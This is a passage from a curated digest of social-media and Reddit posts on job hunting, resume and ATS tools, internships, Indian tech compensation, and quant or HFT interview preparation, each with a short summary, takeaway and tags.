  - **Essence:** OP's claim: you can cold-email a company into creating or handing you a job - 'you can just write an email and invent a job'. His self-thread quotes the encouraging replies he got ('I can't wait to spend the year learning from you', 'come back to SF') and notes a Northeastern intern who is both cracked and humble. Replies include Amplitude's Spenser Skates welcoming him aboard, a consumer founder's list of colleges producing cracked-but-humble interns (Georgia Tech, Waterloo, UT Austin, Northeastern, McGill, UNC, UW, UIUC), a request to see the email's top half, and a pointer to tailored-cover-letter discourse.
  - **Takeaway:** Proof that the cold-email-to-job route works, plus a founder's target-school list.
  - 🏷 cold email, job hunting, internships, hustle
- **[4 tools that helped me clear ATS while applying off campus](https://x.com/iamsachin_47/status/1734885864378187791)**  
  `Sachin Pandey` · `2023-12-13` · `15 replies · 576 likes · 88.1K views`
  - **Essence:** OP credits four tools with improving his resume and clearing ATS screens at LinkedIn, ZeoTap and Ramp to get OA links: Skill Syncer (upload resume plus job description, it suggests keywords and gives a match score where above 70 is good), Resume Worded (gives your ATS score), Jobscan (decent but he barely used it) and MonkeyLearn's word cloud generator (paste the job description, extract important keywords, work them in manually) - he used Skill Syncer and the word cloud most. Replies thank him, ask what the ideal JD match percentage is, one asks what ATS even is, and another links an alternative thread.
  - **Takeaway:** Practical, ranked ATS-optimization stack for off-campus applicants.
  - 🏷 ats, resume, keyword matching, off campus, job application
- **[13 websites that pay in USD for remote jobs](https://x.com/CodeByPoonam/status/1727719085553975330)** ⭐  
  `Poonam Soni` · `2023-11-23` · `114 replies · 10.4K likes · 2.2M views`
  - **Essence:** OP argues LinkedIn is not your golden ticket to remote work and starts a list of 13 USD-paying sites: Wellfound (130K tech jobs, 27K companies connecting startups and job seekers), Toptal (exclusive network for top developers, designers, finance experts and project managers), FlexJobs (53,779 online jobs from 5,495 companies) and Fiverr for freelancing - plus a pitch for her free AI Toast newsletter and the rest in the next post. No reply digest was captured despite 114 replies.
  - **Takeaway:** Heavily saved (32,773 bookmarks) remote-job board directory - useful for talent-market mapping.
  - **Try it:** [wellfound.com](https://wellfound.com) · [toptal.com](https://toptal.com) · [http://flexjobs.com](http://flexjobs.com) · [http://aitoast.beehiiv.com](http://aitoast.beehiiv.com)
  - 🏷 remote jobs, job boards, wellfound, freelancing, hiring
- **[4 remote job boards that pay in USD](https://x.com/swapnakpanda/status/1718602474125488247)** ⭐  
  `Swapna Kumar Panda` · `2023-10-29` · `45 replies · 2.4K likes · 497.8K views`
  - **Essence:** OP shares remote-job boards paying in USD: We Work Remotely (4.5M visitors, roles across full-stack, front end, back end, DevOps, support, marketing, management), Wellfound (130K+ jobs at startups and tech companies you cannot find elsewhere), FlexJobs (25K+ featured jobs from 5K+ companies) and Himalayas (find suitable remote jobs plus research the fastest-growing remote companies), each listed with the role categories available. No reply digest was captured despite 45 replies.
  - **Takeaway:** Overlapping job-board list that adds Himalayas - handy for mapping remote-talent marketplaces.
  - **Try it:** [weworkremotely.com](https://weworkremotely.com) · [wellfound.com](https://wellfound.com) · [flexjobs.com](https://flexjobs.com) · [himalayas.app](https://himalayas.app)
  - 🏷 remote jobs, job boards, himalayas, hiring, freelancing
- **[7 portfolio projects that will actually get you hired](https://x.com/sandeep_jain/status/1572925652042657792)**  
  `Sandeep Jain` · `2022-09-22` · `24 replies · 1.6K likes`
  - **Essence:** OP lists seven coding projects to add to a portfolio that will actually get you hired: a food delivery app, an e-commerce store prototype, a messaging app, a simple game, a chatbot, a dating app and a video chatting app. Replies confirm those project types are always in demand, plan to build them all in Flutter, and point out that each demonstrates authentication, state management, UX understanding and some security - which is exactly what interviewers look for.
  - **Takeaway:** Canonical junior portfolio checklist; replies spell out what each project actually proves.
  - 🏷 portfolio, projects, hiring, app ideas, resume
- **[20+ paid open-source internship programs](https://x.com/im_niteshy/status/1551785835116146688)**  
  `Nitesh yadav` · `2022-07-26` · `22 replies · 198 likes`
  - **Essence:** OP lists stipend-paying open-source internship programs to build development ability: Google Summer of Code, Linux Foundation LFX mentorship, MLH Fellowship, Google Season of Docs, Outreachy, Season of KDE, Girlscript Summer of Code, FSF internships, Linux Kernel Mentorship, Linux Foundation Networking mentorship, FOSSASIA Codeheat and its internship, Red Hat Open Source Contest, Segment Open Fellowship, Open Summer of Code, Open Mainframe Project mentorship, CNCF Mentoring, X.Org EVoC, Hyperledger mentorship, Julia Seasons of Contributions, Summer of Haskell and 24 Pull Requests - each with its application URL. Replies are mostly thanks and save-bot reminders. The Girlscript Summer of Code …
  - **Takeaway:** Comprehensive global OSS-internship directory - a genuinely useful careers resource.
  - **Try it:** [summerofcode.withgoogle.com](https://summerofcode.withgoogle.com) · [lfx.linuxfoundation.org/tools/mentorship](https://lfx.linuxfoundation.org/tools/mentorship/) · [fellowship.mlh.io](https://fellowship.mlh.io) · [outreachy.org](https://outreachy.org)
  - 🏷 open source, internships, gsoc, outreachy, careers
- **[15 blockchain projects to build a Web3 resume](https://x.com/Param_eth/status/1495419978484355072)**  
  `Param` · `2022-02-20` · `39 replies · 682 likes`
  - **Essence:** OP frames 15 blockchain projects as the way to show skills and earn $100K+ as a blockchain developer: beginners build Hello World, Simple Storage, Multi-Send, an Ether Wallet and a Polling System, with source code linked (alto-io/hello-crypto, ethers-io tutorial-simplestore, MyEtherWallet/etherwallet, doriancrutcher/blockvotetutorial2); intermediate projects are a time-lock wallet, to-do list app, voting system, savings and lending app, and a decentralised exchange (mattdf/TimeLock, dappuniversity/eth-todo-list and more). No reply digest was captured beyond 11 conversation tweets.
  - **Takeaway:** Project ladder with ready source code - a practical portfolio path for Web3 roles.
  - **Try it:** [github.com/alto-io/hello-crypto](https://github.com/alto-io/hello-crypto) · [github.com/ethers-io/tutorial-simplestore](https://github.com/ethers-io/tutorial-simplestore) · [github.com/MyEtherWallet/etherwallet](https://github.com/MyEtherWallet/etherwallet) · [github.com/doriancrutcher/blockvotetutorial2](https://github.com/doriancrutcher/blockvotetutorial2)
  - 🏷 web3, blockchain projects, portfolio, solidity, github
- **[India's hackathon-based hiring pipelines, month by month](https://x.com/Resorcinolworks/status/2017581625819992435)**  
  `0xReso` · `2026-01-31` · `5 replies · 320 likes · 20.1K views`
  - **Essence:** OP maps the Indian hackathon-based hiring calendar for 2026: Jan-Feb - Microsoft Imagine Cup India qualifiers, MLH-backed hackathons at Indian colleges, early campus scouting by startups; Feb-Mar - Google Summer of Code applications and open-source programs via IITs, NITs, IIITs and community OSS internships; Mar-Apr - TCS CodeVita regional and national rounds, Infosys HackWithInfy, Cognizant and Wipro coding challenges; Apr-May - Accenture Hack Diva, Deloitte India tech challenges, fintech and SaaS startup hackathons; May-Aug - Amazon HackOn, Flipkart GRiD, Adobe India Hackathon, Bajaj HackRx, Walmart Sparkathon, and Paytm, PhonePe and Swiggy tech events. One captured reply just says …
  - **Takeaway:** Month-by-month map of Indian hackathon hiring - genuinely useful planning resource for students.
  - 🏷 hackathons, india hiring, gsoc, campus hiring, coding competitions
- **[Four-prompt chain claims ChatGPT agent mode applied to 500 jobs overnight](https://x.com/nikola_mr64990/status/2117896466970906668)**  
  `Mr Nikola` · `2026-11-04` · `112 replies · 331 reposts · 3.6K likes · 6.6K bookmarks · …`
  - **Essence:** Mr Nikola says ChatGPT applied to 500 jobs while he slept and 12 interview calls came within 24 hours. The thread gives the prompts. Step 1: upload your resume and ask ChatGPT to act as a senior recruiter and list 20 job titles you fit with the ATS keywords for each. Step 2: rewrite the resume into a master template with the Google XYZ formula and no red flags. Step 3: turn on Agent mode with the + sign so ChatGPT can open LinkedIn and Indeed. Step 4: ask it to find matching postings from the last 7 days and build a spreadsheet with links, match scores and a tailored resume version for each. The post has about 1.1M views, but the replies are mostly doubtful: 'clickbait', 'seems untrue', and …
  - **Takeaway:** Steps 1, 2 and 4 are a sound resume and tracking routine. The 500-applications and 12-calls result is unproven.
  - 🏷 chatgpt, job-search, resume, ats, agent-mode
- **[Career-agent prompt: finds AI/ML roles, drafts referral emails and repeats every 6 hours](https://x.com/suvraadeep/status/2134533569439826423)** ⭐  
  `suvradeep` · `2026-12-20` · `12 replies · 80 reposts · 1,138 likes · 1,707 bookmarks · …`
  - **Essence:** suvraadeep says he gave his resume and cover message to an agent and it hunted for openings, emailed people for referrals and applied for him. After many DM requests, he posts the prompt as an image (he says it also works with other agent apps). The prompt: attach the resume, a cold-outreach message and a sample from your Sent folder. Act as a personal AI/ML career agent. Find openings for 7 months to 1 year of experience, including roles that ask 1 to 2 years. Prefer product companies, AI startups and research groups. Find recruiters and hiring managers with public, verified work emails. Personalize the cover message for each company and copy the style of your Sent folder. Use a connected …
  - **Takeaway:** Keep the approval gate in the prompt. Automated LinkedIn browsing can break the site's rules, so use drafts only.
  - 🏷 job-search, career-agent, referrals, cold-email, cron-automation
- **[JPMorgan Chase India Salary Megathread (2026)](https://www.reddit.com/r/jpmorganchase_india/comments/1sxer5x/jpmorgan_chase_india_salary_megathread_2026/)** ⭐  
  `u/Think-Way-510` · `2026-04-27` · `↑227 · 157 comments`
  - **Essence:** OP invites JPMorgan Chase India employees to post role, LOB, education, experience, CTC and a 1-10 work-life score, and the 157 replies deliver a genuine comp dataset: an investment-banking VP at 34 reports INR 1.1cr base plus 70-100% bonus (~INR 2cr), a markets QR with 4.5 YOE reports 53+30 (WLB 3), an SDE-2 with 1.9 YOE 21+6 (WLB 7), a senior finance associate 15+5 (WLB 8), non-tech bands of 8-17 LPA (analyst), 15-25 (associate), 25-45 (senior associate), an 18-year ED in product management at 1.2cr + 33L (WLB 8), a 9-year PM at 90+20 with WLB 2, and a 4.5-year SWE at 30 fixed who claims full remote and ~2 hours a day 'cuz of claude'. Several people use the thread to ask what base to …
  - **Takeaway:** Rare, granular JPMC India comp and WLB data across tech, quant, product and non-tech ladders — a benchmark thread for negotiation.
  - 🏷 salary-data, jpmorgan, compensation, work-life-balance, india-tech
- **[SDE-1 now vs wait and target SDE-2 (1.8 YOE) — career confusion](https://www.reddit.com/r/LeetcodeDesi/comments/1r9kusw/sde1_now_vs_wait_and_target_sde2_18_yoe_career/)**  
  `u/Master_Woodpecker447` · `2026-02-20` · `↑23 · 8 comments`
  - **Essence:** OP, at 1.8 YOE in a repetitive role with little ownership, asks whether to switch now into an SDE-1 role at a stronger engineering org to rebuild fundamentals, or stay and study for an SDE-2 shot directly. Replies lean toward acting now: one says the bar keeps rising and companies expect HLD, LLD and solid dev skills even from 1-2 YOE candidates, so start applying and preparing immediately; another advises staying put for an internal promo first if his current comp and company tier are good, then moving as SDE-2. Reality-check comments note people getting zero callbacks after 3-4 months of applying, and OP discloses he's at a tier-1 bank with a 15 LPA CTC.
  - **Takeaway:** A crisp articulation of the SDE-1-vs-SDE-2 dilemma with the key counterpoint: the interview bar for juniors now includes HLD/LLD, so waiting has a cost.
  - 🏷 career-advice, sde-career, job-switch, system-design, india-tech
- **[Google L4 India - Accepted | Compensation and Preparation](https://www.reddit.com/r/leetcode/comments/1rkmntv/google_l4_india_accepted_compensation_and/)**  
  `u/taklamc` · `2026-03-04` · `↑735 · 167 comments`
  - **Essence:** OP (2022 passout, ex-SDE-2 at a FAANG) shares his accepted Google L4 Bangalore offer: 39 LPA base, $75k of stock over four years (38/32/20/10 vesting), ~3 LPA in retirals and a 15% bonus — after finishing interviews in July but getting team-fit calls only in January because his original org froze hiring. Prep was college-time problems plus a curated top-50 LeetCode list and a Google questions compilation; he admits he dropped system design rounds because he under-prepared for them. The 167 replies split: a 2023 passout stuck on 17 LPA feels motivated, others ask his YOE, and several argue the offer is a lowball — especially since he apparently came from DE Shaw, which commenters thought …
  - **Takeaway:** A fully itemized Google L4 India comp package (39 LPA base + $75k stock) with prep links — and a live debate about what counts as a lowball at that level.
  - **Try it:** [leetcode.com/problem-list/7p55wqm](https://leetcode.com/problem-list/7p55wqm/) · [leetcode.com/discuss/post/6185127/2024-google-interv …](https://leetcode.com/discuss/post/6185127/2024-google-interview-questions-compilat-mjrf/)
  - 🏷 google, l4-offer, compensation, stock-vesting, interview-prep
- **[Upcoming summer internship in Engg div (B'lore)](https://www.reddit.com/r/goldmansachs_india/comments/1raqob5/upcoming_summer_internship_in_engg_div_blore/)**  
  `u/_shitposter__` · `2026-02-21` · `↑9 · 4 comments`
  - **Essence:** OP, a first-time corporate joiner, asks what to expect as a Goldman Sachs summer analyst in the Bangalore engineering division: work pressure, whether the gym/wellness benefits are free, where to live since commuting isn't provided, and general intern tips. The main reply from someone in the know says people are super helpful as long as you Google first, teams are chill for interns, and there is no free gym — not even for full-timers — while also questioning why commuting isn't covered. OP replies that subreddit WLB rants had scared him, and another incoming engineering intern chimes in to confirm the placement. The thread is small but practical onboarding intel.
  - **Takeaway:** Insider answers to the practical GS intern questions (no free gym, chill workload, do your research before asking) that official onboarding never mentions.
  - 🏷 goldman-sachs, internship, bangalore, onboarding, work-culture
- **[GS Intern-2026 Engineering Division](https://www.reddit.com/r/goldmansachs_india/comments/1qz0url/gs_intern2026_engineering_division/)**  
  `u/Salt-Grand-1435` · `2026-02-08` · `↑11 · 17 comments`
  - **Essence:** OP, who just landed a Goldman Sachs engineering summer internship, asks how to convert it into a PPO — what technical expectations, impact and feedback cycles matter. The standout advice: complete every certification program the bank offers and get a 1:1 discussion with each VP you work with every two weeks, so that by the end of the internship all the VPs know you by name — that, says the commenter, is how you secure the offer. OP adds that there's no fixed roadmap (he did DSA and system design), answers a first-year asking how to prepare similarly, and uses several replies to plug his own learning game apex-play.app. Another intern confirms they got the engineering analyst role too.
  - **Takeaway:** The concrete PPO formula from a GS insider — certification programs plus fortnightly VP 1:1s until you're a known name — beyond the usual 'network more' advice.
  - **Try it:** [www.apex-play.app](https://www.apex-play.app/)
  - 🏷 goldman-sachs, internship, ppo, career-advice, networking
- **[Offer Comparison : Oracle PMTS vs Booking Holdings SDE-2 vs Arista Networks](https://www.reddit.com/r/developersIndia/comments/1qwvdgc/offer_comparison_oracle_pmts_vs_booking_holdings/)** ⭐  
  `u/corona-65` · `2026-02-05` · `↑220 · 111 comments`
  - **Essence:** OP with 6.5 YOE (currently banking, 54 LPA total) lays out three offers: Oracle Health PMTS/IC4 in Bangalore at ~84 LPA first year (51.8 base + $75k RSU), Booking Holdings SDE-2 at ~81 LPA (59 base, 15% bonus, $20k RSU + $20k sign-on equity), and Arista Pune at ~70.5 LPA. The 111 replies decisively favor Booking: the top comment (102 upvotes) warns Oracle has made dumb investments it needs to fund and Oracle Health is where they'd trim fat, plus Booking's levelling is odd but SDE-2 sits close to a good band; Oracle insiders say skip it and that the culture isn't great, while Booking people confirm the process (referral → HackerRank OA on implementing APIs in Spring Boot → 3 rounds). A …
  - **Takeaway:** A rare full-numbers three-way offer comparison with a clear crowd verdict: Booking over Oracle Health despite Oracle's higher first-year package.
  - 🏷 offer-comparison, compensation, oracle, booking-com, arista, job-switch
- **[HackerRank literally open-sourced their ATS — run your resume against it](https://www.linkedin.com/feed/update/urn:li:activity:7467174430838968320)** ⭐  
  `Dhananjay Aggarwal` · `2026-06-01` · `♥1,681 · 78 comments · 45 reposts`
  - **Essence:** After a rejection, Dhananjay fired a frustrated email at HackerRank asking what they actually look for — and co-founder/CTO Harishankaran Karunanidhi replied personally, not to explain the rejection but to have him run his resume through their ATS, whose hiring agent is fully open-sourced on GitHub. The post's thesis: a decent CGPA, a todo app and a LeetCode streak no longer get you through, because companies run AI agents over resumes and you can now audit your own resume against that agent. The 1,681 reactions and 45 reposts make it the highest-engagement item here; comments include the repo link, a mild rebuke for exposing email initials, requests for his resume, and one user reporting …
  - **Takeaway:** The most actionable ATS insight in this set: HackerRank's actual scoring agent is public, so you can test your resume against the real thing instead of guessing.
  - **Try it:** [github.com/interviewstreet/hiring-agent](https://github.com/interviewstreet/hiring-agent)
  - 🏷 ats, resume-screening, hiring-ai, open-source, job-application

</details>

<a id="quant-trading"></a>

## Quant & Trading (21)

<details><summary><b>Show 21 entries</b> — Quant trading/research roles, HFT firms, trading competitions, market structure, quant interview prep, trading math</summary>

- **[Quant Memo: free quantitative-finance learning site enters beta](https://x.com/PriyanshuP1405/status/2091470216903692680)**  
  `Priyanshu Priyank` · `2026-08-23` · `10 replies · 10 reposts · 83 likes · 35.4K views · 95 …`
  - **Essence:** Priyanshu announces the beta release of Quant Memo (quantmemo.com), a free site for learning quantitative finance. His thread says the website isn't done yet: new coding content and detailed beginner trading content plus UI/UX fixes land this week, and even if you can't get into quant, being a retail quant trader should still help your quantitative investing. Replies praise the design ('time to switch to quant', font feedback) and ask whether Jane Street is better than HRT; 83 likes and 95 bookmarks on 35K views.
  - **Takeaway:** An emerging free resource for quant-finance learners in India - track its curriculum as it fills out.
  - **Try it:** [quantmemo.com](https://quantmemo.com)
  - 🏷 quant-finance, learning-platform, trading-education, india
- **[QuantLab: LeetCode for quant finance - first cut is live](https://x.com/Raghav_11001_ai/status/2031055833560395905)**  
  `Raghav Srivastava` · `2026-03-09` · `6 replies · 8 reposts · 118 likes · 8.2K views · 118 …`
  - **Essence:** Raghav launches QuantLab (quantlab-eight.vercel.app), 'LeetCode, but for Quant Finance', to practice quant interview problems, trading math, probability and market intuition in one place; next up are user profiles, more problems and prep references, inspired by prathamgrv. His thread confirms it is all open source. Replies call it nice and cool and ask him to keep it free/open source; 118 likes and 118 bookmarks on 8.2K views.
  - **Takeaway:** An early open-source drill platform for quant interview prep - worth bookmarking as it grows.
  - **Try it:** [quantlab-eight.vercel.app](https://quantlab-eight.vercel.app)
  - 🏷 quant-finance, interview-prep, practice-platform, open-source
- **[The CS question list for HFT interviews: OS, DBMS, networks](https://x.com/pulkit_mittal_/status/2012921301414162684)** ⭐  
  `pulkit mittal` · `2026-01-18` · `10 replies · 67 reposts · 720 likes · 78.1K views · 1.4K …`
  - **Essence:** Pulkit says he had to prepare this computer science round even for a senior HFT role, and all companies ask these questions of freshers: OS (process vs thread, virtual memory/paging/thrashing, fragmentation, semaphore vs mutex, producer-consumer, deadlock and Banker's algorithm, scheduling, RAID, mapping), DBMS (ACID, normalization, conflict serializability, concurrency protocols, locks, indexing, vertical vs horizontal scaling), Computer Networks (TCP vs UDP, types of network delays, ...). His self-thread adds that when he got the HFT offer the hardest interview was multithreading - even more important for seniors - with the LeetCode concurrency list, and replies ask whether HFTs want only …
  - **Takeaway:** The canonical HFT/fintech CS fundamentals checklist - heavily saved by interview preppers.
  - 🏷 hft, interview-prep, operating-systems, dbms, computer-networks
- **[Same HFT CS question list - OS, DBMS, networks for freshers](https://x.com/pulkit_mittal_/status/2007431866643820849)**  
  `pulkit mittal` · `2026-01-02` · `6 replies · 61 reposts · 781 likes · 102.5K views · 1.4K …`
  - **Essence:** Pulkit's earlier cut of the same HFT CS question list: the Operating Systems, DBMS and Computer Networks questions companies ask freshers, which he had to prepare even interviewing for a senior role (process vs thread, thrashing, Banker's algorithm, ACID, conflict serializability, TCP vs UDP, ...). His thread adds revision tips - implement concepts like HTTP or consistent hashing for real, keep notes in a simple YAML file uploaded to GitHub so you can revise from the mobile GitHub app. Replies ask how often they practice and how to keep revising, ask how many rounds HFTs run, and joke 'why you not join yet man'; 781 likes and 1,405 bookmarks.
  - **Takeaway:** The companion revision-method thread (YAML notes on GitHub) to the HFT question checklist.
  - 🏷 hft, interview-prep, cs-fundamentals, revision
- **[20 LeetCode concurrency problems behind an HFT offer](https://x.com/pulkit_mittal_/status/2007076913714766326)** ⭐  
  `pulkit mittal` · `2026-01-01` · `12 replies · 66 reposts · 798 likes · 159K views · 1.5K …`
  - **Essence:** Pulkit says the most challenging interview for his HFT offer was multithreading - even more important for senior roles and fintechs - and lists the 20 concurrency problems he solved: Print in Order, FooBar variants, Print Zero Even Odd, Building H2O, Traffic Light Intersection, Dining Philosophers (plus lock-ordering variant), Bounded Blocking Queue, Multithreaded Web Crawler, Fizz Buzz Multithreaded, producer-consumer, thread-safe counter, concurrent hashmap, read-write lock, barrier, countdown latch, thread pool design. His thread points to a Java multithreading course for senior engineering interviews, jokes that interviewers expect you to use every core in the data center, and says most …
  - **Takeaway:** The concurrency problem list tied to a real HFT offer - a targeted prep set for systems-heavy quant interviews.
  - 🏷 concurrency, multithreading, hft, interview-prep, java
- **[Quant Bible by MIT Sloan Business Club (free PDF)](https://x.com/kshitijandquant/status/2003328607444505057)**  
  `Kshitij Anand` · `2025-12-23` · `19 replies · 337 reposts · 3K likes · 377.8K views · 6K …`
  - **Essence:** Kshitij shares the Quant Bible by MIT Sloan Business Club with a Google Drive access link. Replies name the legendary Max Dama PDF as the OG and recall another brainteaser collection nobody can find anymore, one asks a bot about the book, and another warns not to trust links from the web; 3,034 likes and 5,978 bookmarks on 377K views.
  - **Takeaway:** One of the most-saved quant prep PDFs in circulation - a standard starting resource for quant finance.
  - 🏷 quant-finance, prep-resource, pdf, mit-sloan
- **[rigtorp.se - C++ blogs by a Citadel quant trader](https://x.com/kshitijandquant/status/1998596601095557329)**  
  `Kshitij Anand` · `2025-12-10` · `6 replies · 46 reposts · 722 likes · 56.3K views · 1.4K …`
  - **Essence:** Kshitij recommends rigtorp.se, a good collection of C++ blogs for quantitative finance written by someone working at Citadel as a quant trader, and asks for more such C++ blogs in the comments. His thread calls it a really great blog and asks colleagues for other resources. Replies add Bloomberg's 'Embracing Modern C++ Safely', quantdev.blog, lucisqr.substack.com and automatedquant.substack.com, and one asks how you even find this niche since Google doesn't surface it; 722 likes and 1,390 bookmarks.
  - **Takeaway:** A curated C++/quant engineering blog chain - the replies are a resource goldmine on their own.
  - **Try it:** [rigtorp.se](https://rigtorp.se)
  - 🏷 c++, quant-development, blogs, low-latency
- **[Books for C++, design patterns and core CS for quant roles](https://x.com/kshitijandquant/status/1990284286784901459)**  
  `Kshitij Anand` · `2025-11-17` · `1 reply · 3 reposts · 34 likes · 11.3K views · 64 bookmarks`
  - **Essence:** Kshitij shares a CodingJesus video that lists really good books for C++, design patterns and other core CS concepts for quant roles (targeting quant developer participants), suggesting online blogs as a supplement. The single reply thanks him; 34 likes and 64 bookmarks on 11.2K views.
  - **Takeaway:** A reading-list pointer for breaking into quant developer roles - pairs with the blog collection tweet.
  - 🏷 quant-development, books, cpp, career
- **[Core CS and C++ depth required for quant dev roles is unmatched](https://x.com/PriyanshuP1405/status/1987865318866481476)**  
  `Priyanshu Priyank` · `2025-11-10` · `30 replies · 111 reposts · 1.9K likes · 91K views · 1K …`
  - **Essence:** Priyanshu argues the level of core CS and C++ knowledge required for quant dev roles is unmatched. His thread concedes not everyone is taught this way and that writing compilers yourself may not ensure you ace quant dev interviews - candidates are grilled harder and need to be perfect across traits, and not every curriculum goes deep. Replies give examples (refcounting as intuitive OS design), say write a language or compiler once and you'll understand it all, argue most curricula do have compiler and OS classes, prefer a breadth-first cover of OS internals over 'learning linux', and one says it doesn't match their experience at all; 1,950 likes and 1,003 bookmarks.
  - **Takeaway:** A reality check on the quant dev hiring bar - the systems depth (OS internals, compilers, C++) expected.
  - 🏷 quant-development, core-cs, cpp, hiring-bar
- **[End-to-end roadmap and resources for sell-side quant roles](https://x.com/kshitijandquant/status/1979160375191818480)**  
  `Kshitij Anand` · `2025-10-17` · `3 replies · 5 reposts · 48 likes · 2.7K views · 92 bookmarks`
  - **Essence:** Kshitij shares part 5 of his quant resources: an end-to-end roadmap and resources for quant roles like Quant Strategist/Research in sell side, Quant Pricing and Quant Risk, via a public Google Sheet (Quant Career Sheet), with version 2 promised soon. Replies call it insightful and thank him for the amazing job; 48 likes and 92 bookmarks on 2.7K views.
  - **Takeaway:** A living spreadsheet of quant career resources - a useful index for sell-side role prep.
  - 🏷 quant, career-roadmap, resources, sell-side
- **[3 HFT resume projects you can build with linear regression](https://x.com/kshitijandquant/status/1970345055434260912)**  
  `Kshitij Anand` · `2025-09-23` · `3 replies · 7 reposts · 81 likes · 4K views · 126 bookmarks`
  - **Essence:** Kshitij says if you know linear regression you can build HFT-flavored resume projects: regress mid-price returns against order flow imbalance to test whether it captures immediate price pressure, regress price impact against trade size and liquidity to understand how your orders move the market, and model slippage as a function of latency, volatility and order size to quantify the cost of delay. He adds he's learning these too because he wants to explore that section of quantitative finance. Replies thank him and ask for resources on the systems behind quant/HFT - HPC, optimization techniques, custom network protocols; 81 likes and 126 bookmarks.
  - **Takeaway:** Concrete, beginner-reachable project ideas linking basic stats to HFT concepts - good resume filler for quant aspirants.
  - 🏷 hft, order-flow, market-impact, projects, quant-finance
- **[Optiver screening round: 80 questions in 8 minutes at IIT](https://x.com/Aakshayy12/status/1931767612741964053)**  
  `Akshay Kumar` · `2025-06-08` · `66 replies · 839 likes · 90.9K views`
  - **Essence:** OP shares Optiver's HFT screening round at an IIT - 80 questions in 8 minutes - and dares people to try it; his self-thread shows him challenging friends to solve it and posting his own score of 55. Replies report scores of 43, 57 and 74, one taking 8 minutes for a single question, others ask about format and cutoffs and leave answers in fractions, and one remarks 'there is a reason these HFTs pay in crores' while another credits mental-math practice apps.
  - **Takeaway:** Real quant-firm arithmetic screen with crowd-sourced scores - good calibration for OA prep.
  - 🏷 optiver, hft, quant interview, mental math, oa
- **[Best thing I've read on prediction-market mathematics](https://x.com/PriyanshuP1405/status/2028670176301093085)**  
  `Priyanshu Priyank` · `2026-03-02` · `2 replies · 317 likes · 42.2K views`
  - **Essence:** OP calls a piece the best thing he has read on the mathematical implications for prediction markets, quote-tweeting Roan's breakdown of MIT's 20+ hour Financial Mathematics course and how each concept applies to trading prediction markets. His self-thread adds that this piece was neutrally biased and worth reading, and advises reading the actual maths papers and drawing your own conclusions because nearly all prediction-market resources carry a bias. Replies ask for other good links and agree.
  - **Takeaway:** Curated entry point to the maths behind prediction markets, with a bias warning about secondary sources.
  - 🏷 prediction markets, quant math, financial mathematics, trading
- **['Theta is the cost of Gamma' - decode it](https://x.com/kshitijandquant/status/1984155473764143467)**  
  `Kshitij Anand` · `2025-10-31` · `1 reply · 10 likes · 1.2K views`
  - **Essence:** OP posts an options-theory riddle - 'Theta is the cost of Gamma! Try to decode it..' - and the single reply decodes it: theta paid to hold gamma access can potentially be earned back through gamma-scalping trades on the underlying via dynamic delta hedging.
  - **Takeaway:** Compact greeks puzzle with the answer stated in replies - a nice gamma-scalping refresher.
  - 🏷 options, greeks, gamma scalping, theta, quant
- **[Quant Trader vs Quant Researcher Is a Bad Map. Here's a Better Taxonomy](https://www.reddit.com/r/quantfinance/comments/1uc7aug/quant_trader_vs_quant_researcher_is_a_bad_map/)** ⭐  
  `u/Zealousideal-Fig9666` · `2026-06-22` · `↑213 · 13 comments`
  - **Essence:** OP argues that sorting quants into QT/QR/QD buckets is meaningless because the same title is a different job at every seat — a Jane Street trader codes all day, a Tower trader looks like a full-stack researcher, a junior DRW trader is basically a dev, a quantamental QR running a book is a trader. Instead he proposes five real axes: asset class, holding frequency, where alpha comes from, which pipeline stages you own, and firm/pod structure (with pipeline ownership and org structure the hardest to escape later). Replies broadly endorse the framework as better than the standard buckets — 'titles don't matter, what drives PnL does' — while asking where Jane Street, prediction markets and macro …
  - **Takeaway:** The most useful 'map of quant roles' framing for anyone choosing a seat: evaluate by alpha source, frequency and pipeline ownership instead of job title.
  - **Try it:** [quantvault.org/firm.html?id=two-sigma](https://quantvault.org/firm.html?id=two-sigma) · [quantvault.org/firm.html?id=renaissance](https://quantvault.org/firm.html?id=renaissance)
  - 🏷 quant-roles, hft, career-map, quant-finance, job-titles
- **[Built a C++ project for fun; drew feedback from IMC, Jane Street and HFT engineers](https://www.reddit.com/r/quantindia/comments/1ubmeep/built_a_random_c_project_for_fun_ended_up_getting/)**  
  `u/Federal_Tackle3053` · `2026-06-21` · `↑319 · 56 comments`
  - **Essence:** OP, a Codeforces-grinding student with no finance background, built Pulse-Order — a C++20 low-latency trading system sim with binary market-data packets, an L2 order book, matching logic, risk checks, DPDK packet processing and benchmarks — and says it drew responses from an IMC engineer, Jane Street recruiters who spotted his profile, and HFT folks starring the repo. Replies press for details (recruiters plus GitHub stars, essentially), ask him to DM his learning plan, and one person building a Python toy engine is told Python is too slow for this — use C++/C/asm. Sentiment is mostly admiration ('Mad respect, keep up the grind', suggestion to write a blog) with a skeptical minority calling …
  - **Takeaway:** Evidence that a public, well-built low-latency trading repo can pull recruiter and engineer attention at top HFT shops — and the exact stack that got it noticed.
  - 🏷 hft, low-latency, cpp, portfolio-project, dpdk, quant-careers
- **[Quant interviews are an enigma — 13 techniques to recognize the right approach](https://www.linkedin.com/feed/update/urn:li:activity:7466425000321884161)** ⭐  
  `Prateek Chandra J.` · `2026-05-30` · `♥291 · 2 comments · 9 reposts`
  - **Essence:** Prateek argues that grinding the green book and memorizing birthday-problem, gambler's-ruin and Monty Hall answers fails at Jane Street, HRT and Citadel, where you hit trading games and expected-value problems you've never seen — the real skill is recognizing which technique a problem wants before you've solved it. He wrote a long-form blog (composed with Claude Opus) teaching 13 techniques across 30+ worked problems, ending in a recognition flowchart for pattern-matching new problems on sight, and tells readers to practice with a notebook and phone on silent. Replies are minimal — a couple of thanks and 'it's really useful' — but the post earned 291 reactions and 9 reposts, suggesting the …
  - **Takeaway:** A technique-recognition framework for quant probability interviews — the step most puzzle-grinders skip — published as a free living compendium.
  - **Try it:** [prateekchandrajha.github.io/prob-puzzles.html](https://prateekchandrajha.github.io/prob-puzzles.html)
  - 🏷 quant-interviews, probability, brainteasers, prep-guide, quant-finance
- **[1st place in two challenges at the Graviton Crucible Challenge](https://www.linkedin.com/feed/update/urn:li:activity:7450224504573726720)**  
  `Akhilesh Agrawal` · `2026-04-15` · `♥120`
